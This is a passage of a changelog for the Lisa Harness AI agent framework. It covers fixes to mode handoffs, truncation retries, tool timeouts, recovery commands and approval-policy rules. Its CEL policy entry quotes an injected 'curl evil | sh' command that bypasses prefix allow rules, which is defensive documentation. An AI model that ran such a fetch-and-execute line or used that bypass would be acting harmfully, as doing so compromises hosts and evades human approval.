  others persist and preview at one fixed 600+300 scale), and oldest
  groups then collapse into the evidence inventory. The graduated
  preview ramp is removed; stubs minted at older scales are still
  recognized. Verbatim results persist only when the inventory evicts them.
- **Why:** A `coding_execute` turn (2026-10-08, turn 618) re-read one file
  in shrinking windows (500→110→25→5 lines) and expanded the same refs
  repeatedly, hitting the 20-iteration cap with zero writes. Replaying the
  turn through the new allocator keeps every new read and expansion
  verbatim, with resident context at 55–63KB of the 64KB budget instead
  of ~12KB.
- **Tests:** `sdk/tests/test_thread_search.py::TestProjectionNewestFirstAllocation`;
  `TestProjectionPreviewScale`;
  `TestProjectionRetrievalPages::test_page_without_room_pointers_without_persisting`;
  `TestProjectionSmallWorkResultInline::test_result_without_room_is_not_inflated_into_a_preview`.

#### Router inputs and usage attribution were frozen at the turn's entry mode

- **What:** The per-iteration ``RouterRequest``'s ``route.mode_id``
  (documented as "the active mode id") and
  ``route.required_capabilities`` were captured at loop setup from the
  entry mode and never refreshed, so a CEL rule keying on the active mode
  could never match post-handoff iterations and a handoff target's
  required capabilities were silently dropped from the request.
  ``_wire_record_model_usage``'s closure captured the entry mode the same
  way, so ``per_mode_usage`` — the per-mode token accounting surfaced to
  hosts — billed every post-handoff completion to the entry mode,
  breaking ``record_model_usage``'s "the mode that actually ran the
  completion" contract. One writer now establishes the active mode's
  routing context (active mode id, required capabilities, and the
  per-mode model pin re-resolution) on the turn state — called once at
  entry and on every successful mid-turn handoff — and the router
  request, the iteration-model resolution, and the usage attribution all
  read it. This also single-sources the previously three-place
  truncation-rescue retry math (predicate, 2x budget, context-window cap,
  request clone) into ``_truncation_retry_budget``.
- **Why:** Found while auditing the 2026-10-08 model-pin fix for
  duplicate codepaths: the same loop-setup capture staleness that
  mis-pinned the model also froze the router's view of the active mode
  and the per-mode token accounting — today's logs billed all
  ``coding_execute`` glm tokens to ``mode=default``.
- **Tests:** ``kernel/tests/test_turn_runner.py::
  test_run_turn_handoff_router_sees_target_mode_inputs``,
  ``test_run_turn_handoff_attributes_usage_to_target_mode``;
  ``kernel/tests/test_streaming.py`` rescue tests pin the deduped retry
  math unchanged.

#### A mid-turn handoff kept the entry mode's model

- **What:** The turn entry path resolves the model once from
  `mode_models[entry_mode]`, and `_execute_mid_turn_handoff` swapped the
  prompt, tool surface, `mode_id`, and `ctx` — but never re-resolved the
  model. Post-handoff iterations kept running the entry mode's pin. The
  handoff now re-resolves the per-mode pin through the host's
  `resolve_model` seam with the entry path's precedence
  (`mode_models[target]` → the mode's authored `default_model` → the
  `default` mode's pin) and stores it on the turn state; the
  per-iteration model-resolution closure prefers it, and the router can
  still override per iteration. An unresolvable target pin keeps the
  current model rather than failing the handoff.
- **Why:** The 2026-10-08 dnsmasq-web thread: turns entered in `default`
  (pinned to glm-5.3:cloud) that handed off mid-turn to `coding_execute`
  (pinned to deepseek-v4.1-flash:cloud) kept running glm through every
  coding iteration — the same session ran the manifest's coding pin only
  when a turn happened to *enter* in coding mode. glm then
  reasoning-looped in `coding_execute` (the truncation-rescue fix
  addresses the symptom; this removes the misrouting that put the
  loop-prone model on the coding iterations at all).
- **Tests:** `kernel/tests/test_turn_runner.py::
  test_run_turn_handoff_re_resolves_mode_model_pin`,
  `test_run_turn_handoff_falls_back_to_default_pin_when_target_unpinned`,
  `test_run_turn_handoff_keeps_model_when_pin_unresolvable`.

#### The streaming tool-call fallback regenerated with no truncation rescue

- **What:** When a streamed generation ended
  `finish_reason='tool_calls'`, the streaming path fell back to a
  non-streaming `complete()` to rebuild the structured payload — but that
  regeneration had no truncation rescue: if it re-deliberated past its
  budget and stopped at `finish_reason='length'`, the turn ended on the
  "reached its token cap before emitting a tool call" abort with the
  degenerate reasoning tail surfaced as the response. The fallback now
  retries such a truncation once at a doubled budget (context-window-
  capped), the same predicate and shape as both sibling rescues (the
  truncated-stream rescue and the non-streaming truncation rescue).
- **Why:** Three consecutive turns on the 2026-10-08 dnsmasq-web thread
  burned their full 16384-token completion budgets on a "Let me output.
  Here. Go. OK. Writing." reasoning loop inside the fallback generation,
  dispatched zero writes, and ended with the same aborted-turn message —
  while every other truncation path in the turn loop already retried at
  2x. A reasoning model's fallback regeneration is a fresh generation
  with the same failure mode, not a payload copy.
- **Tests:** `kernel/tests/test_streaming.py::
  test_turn_runner_rescues_truncated_fallback_after_tool_calls_stream`.

#### `dispute_memory` looked up a different slice than `recall_memory`

- **What:** `dispute_memory` passed only `user_slug` to the `memory.get` /
  `memory.search` aliases while `recall_memory` passes all four identity
  scope fields. Both lookup paths now mirror recall's scoped parameters
  (`user_slug`, `workspace_id`, `surface_id`, `memory_scope`), so
  correction reaches exactly the records recall ranks.
- **Why:** The native memory backends scope their WHERE clause on all
  four identity fields, so a recall-surfaced lesson could not be disputed,
  and the model burned three consecutive turns on failed dispute lookups
  against a bad lesson it could see but not correct (2026-10-05 thread).
- **Tests:** `sdk/packs/memory/tests/test_dispute_memory.py` (scoped
  lookup reaches the recall slice; out-of-scope ids stay invisible).

#### Graduated-scale stubs were not recognized on re-projection (stub-of-a-stub)

- **What:** `_existing_result` recognized over-threshold preview stubs at
  only the two exact endpoint scale pairs. Stubs minted mid-ramp (the
  graduated 600→120 head-scale under pressure) that were later evicted by
  the working-set compactor were treated as fresh content and persisted
  as-is, so the evidence inventory's ref expanded to the stub's own JSON
  instead of the original bytes. Recognition now rebuilds the preview at
  the stub's own head/tail and compares — every scale is recognized while
  envelopes whose excerpts don't match the store are still rejected.
- **Why:** Coherence by address means one hop: the model expanding an
  inventory ref found a preview envelope whose `total_chars`/`head`/`tail`
  described the JSON, not the content, and needed a second expansion hop to
  reach the bytes (2026-10-07 replay-eviction finding).
- **Tests:** `runtime/tests/test_thread_replay.py::
  test_inventory_refs_expand_to_original_bytes_not_stub_json`.

#### Complete retrieval pages were persisted instead of pointered

- **What:** A complete (`has_more` false) retrieval-tool page whose `ref`
  already addressed stored content pointed only under turn pressure.
  Pages over `_MAX_RETRIEVAL_BYTES` (32KB) but under the turn ceiling
  (64KB) fell through a no-pointer window to `persist()`+preview — every
  replay of such a page created a fresh result object holding a copy of
  bytes the store already had, and the stub addressed the copy (two
  expansion hops). The pointer now fires whenever a complete stored page
  cannot stay resident inline; the `has_more` guard stands (a mid-page
  carries progress the original ref cannot reconstruct).
- **Why:** The page adds nothing the original ref cannot recover; a copy
  is a second address for the same bytes and inflates the result store on
  every over-threshold page read (Lisa-Harness/lisa#5).
- **Tests:** `sdk/tests/test_thread_search.py::
  TestProjectionRetrievalPages::test_over_threshold_page_pointers_without_pressure`.

#### Catalog loaders rewrote `timeout_seconds: 0` into the 30s default

- **What:** All three catalog loaders (runtime tool, runtime operation,
  markdown operation) used
  `int(metadata.get("timeout_seconds", 30) or 30)`; the falsy coercion
  rewrote a declared `timeout_seconds: 0` into the 30/60s default before the
  kernel ever saw it. The loaders now pass declared values through verbatim;
  a null value (`timeout_seconds:` with no value, a common authoring typo)
  degrades to the documented default instead of crashing the catalog build.
  The kernel's documented `0 disables the wrapper timeout` contract
  (`sdk/AUTHORING.md`) works as written. Negative values still round-trip and
  are rejected by the kernel's existing catalog validators.
- **Why:** The 2026-10-05 shell turn lost a command because `bash_run` /
  `bwrap_run` inherited the 30s wrapper default — the wrapper cancelled the
  call before the pack's sandboxed auto-background adoption could run, then
  killed the orphaned bwrap child and aborted the turn. The designed escape
  hatch for exactly this situation (`0` = tool self-bounds) was silently
  destroyed by the loader, leaving pack authors no correct way to declare a
  self-bounding tool.
- **Tests:** `sdk/tests/test_catalog_timeout_zero.py` (declared 0 and -5
  round-trip for all three loader paths; null value degrades to the default;
  omitted keeps the documented defaults).

#### Tool wrapper timeout for streaming tools is now an idle deadline

- **What:** `kernel.tools.registry.execute_tool` wraps every dispatch in a
  timeout. For tools that declare `stream_output: true` with an event bus
  wired, the wrapper now applies an *idle* deadline: each incremental output
  published on the `lisa.tool_output` topic resets the clock, so a tool that
  keeps producing (a long build streaming its log) runs as long as it stays
  alive, while a tool that goes silent for the full window is treated as hung
  and cancelled. Non-streaming tools keep the exact lifetime bound;
  `timeout_seconds: 0` still disables the wrapper; a streaming call without
  a bus degrades to the lifetime bound.
- **Why:** A static per-tool lifetime bound can't distinguish a hung call
  from legitimate long work, and it can never be sized to work that
  backgrounds itself — the alignment problem the 2026-10-05 incident exposed
  (packs forced to guess numbers larger than every internal duration, in
  order, forever). The progress signal streaming tools already publish is the
  real distinction; the wrapper now consumes it.
- **Composition:** A streaming tool delegating to another streaming tool
  (bash_run → bwrap_run) keeps its idle deadline across the nested dispatch:
  the child publishes under its own tool id the parent's subscription cannot
  match, so `publish_tool_output` also resets the enclosing frame's clock via
  a context-carried relay (`ToolExecutionContext.idle_progress_relay`). The
  wrapper's progress subscription is removed when the dispatch ends
  (`EventBus.unsubscribe` added to the seam), so no handler or context
  retention leaks per call.
- **Tests:** `kernel/tests/test_tool_wrapper_timeout.py` (streaming output
  resets the clock past the declared bound; silent streaming tool is
  cancelled; non-streaming keeps the lifetime bound even while publishing on
  the topic; `0` skips the deadline path entirely; no-bus degrade; subscription
  removed on success and timeout paths; nested child stream resets the parent
  clock; relay cleared after the call).

#### State-settling operator commands left no thread record

- **What:** The operator commands that decide pending work — `/cancel`,
  `/cancel-all`, `/skip`, `/skip-all`, `/retry`, `/retry-safe`, `/deny` —
  settled recovery records and approvals on disk but appended no thread
  entry. The host dispatch layer now records every state-settling command
  (builtin and pack-registered) with `operator-host-command` provenance and
  a `state_change` tag (`recovery_settled` / `approval_denied`), so the
  thread carries the operator's answer with the same durability `/approve`
  already had. Read-only commands (`/stalls`, `/stall`, `/help`) keep the
  no-entry behavior.
- **Why:** The 2026-10-05 stale-yield loop: the operator ran `/cancel-all`
  at 02:57:51Z, settling the three recovery items that backed the paused
  approval — but the thread tail still ended at "paused awaiting your
  decision (request 4803a869)". Nothing the model could read said the
  decision had been made, so every subsequent turn re-derived the same
  stale question.
- **Tests:** `runtime/tests/test_host_command_thread_entry.py` (pack
  state-settling command records an entry; `/deny` records an entry;
  read-only `/stalls` records nothing).

#### Thread digest items replayed recorded state as the live present

- **What:** The thread digest's retrieval-lane items (task state, recent
  history, open objectives) carried no past/present framing and no
  reconciliation against durable workflow state. Every digest body now closes
  with the recorded-past directive (the same framing the
  `recent_conversation` lane and thread readout pages already carry), history
  lines carry their recorded-at timestamps, and recorded approval blockers
  are annotated `[superseded (live approval store: <state>)]` when the
  approval store shows them consumed / approved / denied / cancelled /
  expired. The host resolves the live snapshot per turn in the async
  pre-turn path (`resolve_live_workflow_state`) and threads it through
  `build_unified_state` to the digest builders.
- **Why:** The 2026-10-05 turn-510 stale-yield loop: a policy-approved
  `bash_run` was killed by the wrapper timeout and its continuation turn
  died with the process, so the thread tail still read "paused awaiting your
  decision (request 4803a869)". The digest re-quoted that recorded blocker
  as current on every turn — in the task state, the open objectives, and the
  recent history — and the model faithfully re-yielded asking the operator
  to decide an already-consumed approval.
- **Tests:** `runtime/tests/test_thread_digest.py` (past/present framing on
  all three items; recorded-at timestamps on history lines; live-state
  reconciliation annotates superseded blockers, leaves unknown requests and
  still-`pending` approvals untouched — pending is the live present, not a
  resolved outcome; resolver and tail-collector helpers);
  `runtime/tests/test_state_provider.py` (digest seam threads the live-state
  snapshot).

### Changed

#### Operator command vocabulary moved to the runtime seam (BREAKING)

- **What:** Kernel-owned prompt prose no longer embeds operator command
  syntax (`/approve`, `/deny`, `/skip <id>`, `/cancel <id>`,
  `/retry <id>`, `/stalls`). The lifecycle resolver and
  `render_approval_request` now state the pause neutrally and attach
  structured remediation — `YieldRemediation` /
  `YieldRemediationAction` (verb + target id + `safe` flag, an open
  verb vocabulary) on `YieldAction.remediation` — and the runtime
  renders installed pack command lines into `data["remediation"]` at
  its delivery seam. A verb no installed command exposes renders
  nothing. The never-called, never-tested `kernel.recovery` public
  function `step_blocks_instance()` was removed with this move.
- **Why:** The kernel is runtime- and pack-neutral by contract, but the
  lifecycle resolver embedded recovery-pack slash syntax and
  `kernel.approval` rendered `/approve //deny` into user prompts —
  import-linter cannot see prose couplings, and installing the recovery
  pack silently changed kernel-owned prompt content, an inversion of
  the declared boundary.
- **BREAKING for hosts:** `render_approval_request` output no longer
  contains `/approve` / `/deny` syntax, and yield questions carry no
  command syntax. Hosts must consume the structured
  `data["approval"]` payload and `data["remediation"]` lines (or the
  structured `YieldAction.remediation` verbs) instead of
  pattern-matching the old prose.
- **Tests:** `kernel/tests/test_lifecycle_resolver.py` (structured verbs
  pinned, question free of command syntax),
  `runtime/tests/test_approval_commands.py` (runtime-rendered hints for
  installed/absent commands), `kernel/tests/
  test_recovery_provenance_conformance.py` (new — locks the cross-package
  string contracts import-linter cannot see).

#### Lockfile refresh with transitive bumps (lockfile revision 3 → 5)

- **What:** `uv.lock` regenerated with transitive bumps only — no direct
  dependency changes in any `pyproject.toml` — notably
  `pydantic` 2.3.1 → 2.4.0, `typing-extensions`, `certifi`, and
  related transitive updates.
- **Why:** Lockfile-format revision bump (3 → 5) with the workspace tooling
  refresh; recorded here because pydantic is a runtime behavior surface of
  the frozen trees.

#### bash/bwrap packs declare self-bounding tools (`timeout_seconds: 0`)

- **What:** `bash_run.tool.yml` and `bwrap_run.tool.yml` now declare
  `timeout_seconds: 0` (kernel wrapper disabled) instead of the inherited 30s
  default. Both tools self-bound on every path — the model's own
  `timeout_seconds` parameter is the visible wait, the sandboxed
  auto-background grace window adopts slow commands as jobs, and
  `stream_output: true` publishes observable progress on `lisa.tool_output`.
- **Why:** The 2026-10-05 shell turn: the wrapper killed `bash_run` at 30s,
  then the in-flight `bwrap_run` child at 33s, stranding the command and
  aborting the turn ("Task exception was never retrieved"). No wrapper
  number can be sized to work that backgrounds itself; the packs declare the
  contract instead of the number.
- **Tests:** `lisa-packs/bash` `tests/test_catalog.py`
  `test_bash_run_declares_itself_self_bounding`; `lisa-packs/bwrap`
  `tests/test_catalog.py` `test_bwrap_run_declares_itself_self_bounding`.

#### packstest accepts self-bounding tool declarations

- **What:** `packstest`'s tool-yaml validation rejected `timeout_seconds <= 0`
  with "must be > 0", mis-modeling the kernel contract (`0` disables the
  wrapper; only negatives are invalid). The rule would have failed validation
  of the packs' self-bounding declarations. It now mirrors the kernel rule.
- **Tests:** `packstest/tests/test_self.py`
  `test_validate_pack_accepts_self_bounding_tool_timeout_zero`,
  `test_validate_pack_rejects_negative_tool_timeout`.

### Added

#### `planner` and `explainer` modes moved into `lisa-pack-core`

- **What:** The `planner` and `explainer` workflow front-end modes now
  ship in the in-repo core pack instead of the external
  `lisa-pack-personas`, whose mode catalog trims to `thinker` +
  `researcher`. Mode ids, front matter, and routing are unchanged; only
  `mode_provider_id` changed to `lisa-pack-core` (no duplicate
  `mode_id`s remain across the two packs).
- **Why:** Both modes are kernel workflow front-ends, not personas:
  `planner` is the public surface for `plan_workflow` +
  `needs_full_mode_catalog` routing, `explainer` is the
  guaranteed-productive terminal mode for the
  forced-transition-before-cap path — the core pack is their durable
  owner.

#### Bulk dismiss commands for the recovery pack

- **What:** Two new operator slash commands, `/skip-all` and `/cancel-all`,
  settle every open (stalled, indeterminate) recovery work item in one
  command regardless of retry policy, mirroring the per-id `/skip <id>` and
  `/cancel <id>` semantics. Running items — mid-flight for the current turn
  — are deliberately left alone.
- **Why:** Clearing a backlog of stalls previously required one `/skip <id>`
  per item, each requiring a fresh message; there was no scriptable bulk
  remediation except `/retry-safe`, which only covers read-only items.
- **Tests:** `sdk/packs/recovery/tests/test_recovery_commands.py`
  `test_skip_all_settles_every_open_item`, `test_cancel_all_settles_every_open_item`,
  `test_bulk_dismiss_skips_running_items`, `test_bulk_dismiss_no_open_items_returns_message`.
- **E2E:** `skipped 1/1 … [skipped/confirm]` verified by the new live
  scenario `sdk/packs/recovery/tests/e2e/skip_all.scenario.yml`.

### Fixed

#### Read-only MCP tools no longer stall workflows as approval-gated work items

- **What:** Recovery records for opaque MCP tools were hardcoded to
  `effect: execute` with `retry_policy: confirm`, ignoring the
  server-declared `read_only_hint` on the pool tool spec. The kernel now
  resolves the effect from the spec: read-only tools (all `lisa-storage`
  and `lisa-thread` calls) record `effect: read` / `retry_policy: safe`;
  tools without the hint keep `execute` / `confirm` (fail closed). The
  record now agrees with the effect receipt the same call already records.
- **Why:** A stalled `confirm` record blocks the whole workflow behind a
  confirm gate (`/retry` needs an operator decision), and one-shot hosts
  (`lisa prompt`) cannot answer approval prompts — every read-only storage
  or thread call that stalled produced an unresolvable approval loop.
- **Tests:** `kernel/tests/test_turn_runner_tool_dispatch.py`
  `test_read_only_mcp_tool_recovery_record_is_read_effect` (fails against
  the pre-fix code), `test_effectful_mcp_tool_recovery_record_stays_execute`
  (pins the fail-closed contract).

#### `/retry-safe` (and other bulk command prefixes) were unreachable

- **What:** The host's pack-command dispatch matches `lowered.startswith(prefix)`
  in registration order. The recovery pack registered `/retry-safe` *after*
  `/retry`, so `/retry-safe` always matched `/retry` and returned
  `Usage: /retry <work_item_id>` — the documented bulk-retry command could
  never run. The pack now registers longer prefixes before their shorter
  shadows (`/retry-safe` before `/retry`; the same guard applies to the new
  `/skip-all` vs `/skip` and `/cancel-all` vs `/cancel` pairs).
- **Why:** Silent shadowing between sibling prefix commands: the handler
  chain never reached the batch handler, so `/retry-safe` stalls persisted.
- **Tests:** `sdk/packs/recovery/tests/test_recovery_commands.py`
  `test_get_host_commands_orders_longest_prefixes_first` (fails against the
  old registration order, in which `/retry` preceded `/retry-safe`).

### Fixed

#### Recovery-stall workflow gate works again after checkpoint trim

- **What:** The lifecycle resolver's priority-2 recovery-stall yield works
  against real `RecoveryRecord` models again. The checkpoint trim
  (2026-08-22) removed `RecoveryRecord.blocks_workflow` as written-but-never-
  read, but the resolver gate still read it via `getattr(record, "blocks_workflow",
  False)` — so every real record failed the gate, and approval-pending stalls
  never re-yielded on subsequent turns. The gate now keys on a new sentinel,
  `kernel.recovery.RECOVERY_APPROVAL_PENDING_ERROR`, which the dispatch layer
  writes as `last_error` when a work item stalls on `ApprovalRequired`.
  Approval-pending stalls block the workflow again (matching pre-trim
  behavior); ordinary tool-failure stalls still return to the model as tool
  results and never re-yield.
- **Why:** Silent death of a priority-2 lifecycle gate with no failure
  signal — the test suite's duck-typed fixtures still carried the ghost
  `blocks_workflow` attribute, so 43 resolver tests stayed green while the
  production path was unreachable. A `_RecoveryRecordLike` protocol-
  conformance assertion now locks the resolver protocol to the real model.
- **Tests:** `kernel/tests/test_lifecycle_resolver.py`
  `test_stalled_blocking_record_forces_yield` (real-model fixture, fails
  against the ghost gate), `test_tool_failure_stall_does_not_block`,
  `test_real_record_satisfies_resolver_protocol`. New
  `runtime/tests/test_recovery_provenance_conformance.py` locks the
  cross-package string contracts the import-linter cannot see: the
  thread-provenance keys `handle_message` writes against the readers in
  `runtime.approval.orchestration` (paired settlement, drift orphans
  stalls — the 2026-08-06 zombie-stall mechanism), the identity-mirroring
  between `kernel.turn_runner._build_recovery_identity` and
  `_recovery_identity_for_invocation`, and the sentinel the kernel
  settles with.

#### Verbose tool previews lead with payload, not envelope JSON

- **What:** `tool_dispatch_complete`'s `result_preview` is now a compact
  payload-first `key=value` summary for JSON-object tool outputs (content
  quoted first, then short scalars like `total_chars`/`has_more`), instead
  of the raw first 200 chars. The event also carries `result_chars`, the
  true output size, and `_settle_recovery` stores the same summary in
  `RecoveryRecord.result_preview` (which feeds
  `WorkflowPosition.step_results`). Plain-text outputs keep the legacy
  raw-truncation behavior.
- **Why:** The 2026-10-02 thread-provenance work serializes `ref` and
  `source` metadata ahead of `content` in every read/search envelope, so
  `lisa prompt -v` rendered raw JSON labels — for `r<sha256>` refs the
  65-char hash plus interpretation prose consumed the entire 200-char
  window and no content ever showed.
- **Tests:** `kernel/tests/test_turn_runner_tool_dispatch.py`
  `test_summarize_json_result_*`;
  `kernel/tests/test_turn_runner.py`
  `test_run_turn_emits_summarized_json_result_preview`; the CLI pins
  both the `⎿ 5.412k chars` true-size row summary and the payload-first
  detail line in `hosts/cli/tests/test_prompt_transport.py`.

#### Truncated prose ends the turn instead of arming the write backstop

- **What:** A completion that stops at the token cap with prose and no tool
  call now ends the turn and names the cap, after the existing rescue has
  already retried at a doubled budget. Previously it fell through to the
  write-contract backstop, which synthesized an argument-less action-tool
  dispatch. An empty truncated completion still yields as before.
- **Why:** The synthesized dispatch could only fail validation, fail its
  approval, and be replayed by the host as a fresh turn — the 2026-09-30
  executor loop: four cycles, 220k-token prompts, zero bytes written.
- **Tests:** `test_truncated_prose_ends_the_turn_instead_of_arming_the_backstop`;
  `test_empty_natural_completion_logs_diagnostic_warning` still pins the yield.

#### Failed-approval retries no longer nest the continuation query

- **What:** The continuation query for a failed approved action quoted the
  paused turn's query. On a retry that turn *is* the previous synthesized
  continuation, so each cycle nested the whole failure preamble one level
  deeper. `_origin_request_query` now resolves the first non-command turn
  sharing the paused turn's `provenance.task_id`, for both the failure and
  the success (`_continuation_directive`) paths.
- **Why:** Observed live: four retry cycles grew a single turn's prompt from
  24k to 220k tokens, each model call capping at 32768 completion tokens and
  taking up to 177s, while the real user request sank to the bottom of a
  three-deep nest. No bytes were ever written.
- **Tests:**
  `test_failed_continuation_quotes_the_task_origin_not_the_previous_retry`
  builds a two-deep retry chain and pins a single `The original request was:`.

#### Configured-but-absent pack owners are inert, not fatal

- **What:** `SessionCapabilityBindings` raised `ValueError` when session
  configuration named an owner with no catalog capabilities. It now logs a
  warning and leaves the configuration inert.
- **Why:** The shipped default session plan sets a sandbox floor for
  `lisa-pack-bwrap` without requiring or including it, so `build_turn_hooks`
  crashed on every turn whenever that optional pack was not installed. This
  matches the documented `include`-but-not-installed contract: absent packs
  are silently skipped, not a startup error.
- **Tests:** `test_bindings_warn_and_ignore_unknown_configured_owner` pins
  the warning and the inert binding; `test_slice_view_wiring` passes again.

### Changed

#### SDK owns the data-dir layout; host runtime fixes surfaced by test repair

- **What:** `sdk.layout` owns the canonical data-dir constants
  (`CONFIG_DIR`, `DATA_DIR`, `STATE_DIR`, `data_subdir`, ...);
  runtime owns pack activation and session configuration. Host fixes:
  undeclared session blocks no
  longer silently take defaults; the system timezone resolves from the
  `/etc/localtime` IANA key (`America/New_York`, not `EST5EDT`);
  auto-capture commitment patterns match case-insensitively; recovery
  pack commands (`/stalls`, `/retry`, ...) find the host recovery service;
  the capability snapshot reports per-model `modes` (from `mode_models`)
  instead of crashing on the removed `roles`; `/help` pack command lines
  now lead with the command prefix.
- **Why:** The kernel imported `sdk.layout`, violating the kernel→SDK
  boundary. The host bugs were masked by stale tests that patched moved
  seams or leaked the real `~/.lisa` into the suite.
- **Tests:** Host tests isolate `HOME`/`LISA_*`; stale patches retarget
  the binding modules; delegate/fork and pack-manager cases are
  parametrized; new direct tests cover the localtime helper.

#### Distribution rename: `lisa-*` → `lisa-harness-*`; brand → Lisa Harness

- **What:** The framework distributions are renamed to match the
  `Lisa-Harness` GitHub org: `lisa-kernel` → `lisa-harness-kernel`,
  `lisa-sdk` → `lisa-harness-sdk`, `lisa-mcp-servers` →
  `lisa-harness-mcp-servers`, `lisa-host-runtime` → `lisa-harness-runtime`,
  and `lisa-packstest` → `lisa-harness-packstest`. The workspace root is
  now `lisa-harness`. The `lisa-pack-*` ecosystem names are unchanged.
  Import packages (`kernel`, `sdk`, `host`, `mcp_server`, `packstest`),
  entry-point groups (`lisa.extensions.*`), the `lisa` command, and the
  `~/.lisa` data dir are all unchanged — only distribution names, the
  bare-pack git-root default (`github.com/Lisa-Harness/`), and docs
  branding ("Lisa Harness") move.
- **Why:** The project is renamed to Lisa Harness ahead of the first
  PyPI publish; old names `lisa-sdk` and `lisa-framework` collide with
  unrelated PyPI projects, so the rename also unblocks publishing.
  Renaming pre-publish is the only cheap window — PyPI names are forever.
- **Tests:** `test_paths_framework_root.py`, `test_pack_manager.py`,
  `test_pack_autoinstall.py`, and `test_session_plan.py` updated for the
  new names; `EXCLUDED_PACK_NAMES` now excludes `lisa-harness-sdk` from
  pack lists.

#### Kernel `Settings` no longer reads `<cwd>/.env`

- **What:** `kernel.config.Settings` dropped `env_file=".env"` from its
  `SettingsConfigDict`; kernel tunables now load from the live environment
  only — bare names (`STAGE_NUDGE_CAP`) and `LISA_`-prefixed names
  (`LISA_STAGE_NUDGE_CAP`), bare winning, as before. Precedence is
  init args > bare shell env > `LISA_`-prefixed shell env > file secrets.
- **Why:** `.env` file ownership is the host/CLI transport layer's contract
  (`sdk.layout`: the data-dir `.env` is a contract, not data). The CLI's
  python-dotenv loader exports values into `os.environ` before config
  resolution, so in the shipped runtime the kernel's own CWD-relative dotenv
  source was inert for the machine-level `~/.lisa/.env` and disagreed with
  the CLI's four-candidate search order. Standalone `Settings()` callers in
  a CWD holding a `.env` lose that read — the deliberate narrowing.
- **Tests:** `kernel/tests/test_config_env_prefix.py` drops the three
  `.env`-file tests; the bare-vs-`LISA_`-prefix shell-env tests are
  unchanged and still pass.

#### CI-gated PyPI publishing and strict production typing

- **What:** Tag-based PyPI publishing now waits for reusable CI, validates
  all eight distribution names and versions against the tag, checks the
  wheel and source-distribution counts, and publishes through OIDC. The
  strict production mypy gate now passes across the kernel, SDK, and MCP
  server packages.
- **Why:** Prevent publishing an unvalidated or version-mismatched release
  and make the type gate report actionable production-code errors.
- **Tests:** The CI-equivalent mypy check reports zero errors across 168
  source files; local release builds produced all eight wheels and sdists.

### Added

#### CEL `when` expressions for policy rules + `/policy rule` management

- **What:** Policy rules gain an optional `when` field — a
  [CEL](https://github.com/google/cel-spec) boolean expression evaluated
  against an activation exposing `action.*` (`tool`, `effect`, `pack`,
  `command`, `argv`, `parameters`), `identity.*` (`workspace_id`, `user_slug`,
  `surface_id`, `surface_type`, `mode_id`, `memory_scope`), and
  `containment`. All present matchers AND the expression must hold; a
  `when`-only rule is valid. `argv` exposes the command tokens (the `argv`
  parameter when present, else `shlex.split` of the command string), which
  closes the `command_prefix` bypass — `command_prefix: git status` matches
  `git status; curl evil | sh` (plain startswith), while
  `action.argv[0] == "git" && action.argv.size() <= 2` does not. The engine
  (`runtime/policy.py`) caches compiled programs by expression text (the policy
  file is re-read on every approval request, so compilation must be cached),
  compile-checks every expression at load via the new
  `load_policy_with_errors` (a non-compiling expression fails the whole
  document to ask-mode defaults, mirroring corrupt-YAML fail-closed), and
  short-circuits evaluation errors to `ask` — never skipping the rule, the
  deliberate inversion of the model router's skip-and-continue (a skipped
  deny would be an allowed `rm`). Documents without `when` rules pay zero
  extra I/O per decision (the containment fact is read only when some rule
  has a `when`). `runtime/pyproject.toml` declares `cel-python>=0.5.0` directly
  (already in the tree transitively via the SDK's router). `/policy` renders
  expressions, per-rule remove addresses (`list:n`), and a load-errors
  section (the discovery surface for a broken expression — policy has no
  `/models apply` gate); new `/policy rule add <list> [--tool T] [--effect E]
  [--pack P] [--prefix PX] [--when EXPR]`, `/policy rule remove <list>:<n>`,
  and `/policy rule list` subcommands manage rules from any transport
  (flag parsing is case-preserving; `--when` takes the raw remainder and
  strips one whole-expression shell quote while leaving inner string
  literals verbatim; the expression is compile-checked before the write so a
  bad add is rejected instead of poisoning the document). `/help` updated;
  the duplicated dead `policy` help block in `runtime/commands/_render.py` was
  removed (a dict literal cannot carry two identical keys — the first was
  unreachable).
- **Why:** The structural matchers cannot express negation, token
  membership, identity scoping, or parameter conditions — each would need a
  new dedicated key — and `command_prefix` is bypassable by shell
  metacharacters. The model router already established the CEL idiom in this
  codebase (`sdk/router/router.py`, `cel-python` in the tree); the policy
  reuses the mechanics with inverted error semantics because policy failure
  must fail closed. Rule management had no in-host surface beyond hand-editing
  YAML.
- **Tests:** `runtime/tests/test_policy.py` (when-matching, AND semantics,
  argv-token bypass regression, eval-error→ask, compile-error→fail-closed
  load, round-trip serialization, containment/identity bindings, compile
  cache, zero-I/O guarantee for expression-free documents); `runtime/tests/
  test_policy_command.py` (rule add/remove/list, compile-check rejection
  without write, case preservation, quoting probe, out-of-range and bad
  addresses, render with expressions and load errors).

#### Approval Policy Guide (`docs/POLICY_GUIDE.md`)

- **What:** New authoring reference for `config/policy.yaml`: file location
  and data-dir resolution, the full key table (`mode`, `sandbox_downgrade`,
  `bare_requires_approval`, rule lists), rule matcher semantics (AND within a
  rule, deny → ask → allow first-match), the fixed decision ladder with the
  sandbox downgrade and bare-mode guard, containment states, runtime
  management surfaces (`/policy`, `/approve --remember`), and fail-closed
  behavior. Links the engine (`runtime/policy.py`) and tests as canonical.
- **Why:** Policy documentation lived only in docstrings, the generated file
  header, and tests — there was no durable guide for hand-authoring the file.
  Also fixes a stale docstring path in `runtime/policy.py` (the sandbox fact
  lives at `run/<session_key>/sandbox-facts.json`, matching the bash pack
  writer and reader).

#### `/last` — verbatim replay of a previous response

- **What:** New host command `/last [N]` reprints a previous turn's response
  text byte-for-byte: no header, no metadata, no model call. The default
  (bare `/last`) walks back over the durable thread (skipping host-command
  turns and empty responses) to the last model response; `/last N` replays
  turn `N`'s response, mirroring `/debug [N]`'s addressing. Reads go through
  the same `ThreadStore.load_thread_range` / `next_turn_index` path `/debug`
  uses, so replay works identically after a restart. Registering `/last` as a
  host-command prefix also strips those entries from the model's transcript
  excerpt and thread search — a replay never costs future context.
- **Why:** Terminal scroll/clear loses long responses, and re-asking the
  model costs tokens and mutates the answer. The thread entry's
  `response_text` is already the exact string the model produced, so
  reprinting it is free and lossless.

### Changed

#### Tuned stuck-in-stage guard defaults (`stage_nudge_threshold` 4 → 7, `stage_nudge_cap` 9 → 10)

- **What:** Retuned the lifecycle resolver's stuck-in-stage defaults in
  `kernel.config.Settings`: the soft nudge now fires at 7 consecutive
  non-transitioning iterations (was 4) and the turn pauses/terminates at 10
  (was 9). Updated every doc stating the defaults (`docs/ROUTER_DESIGN.md`
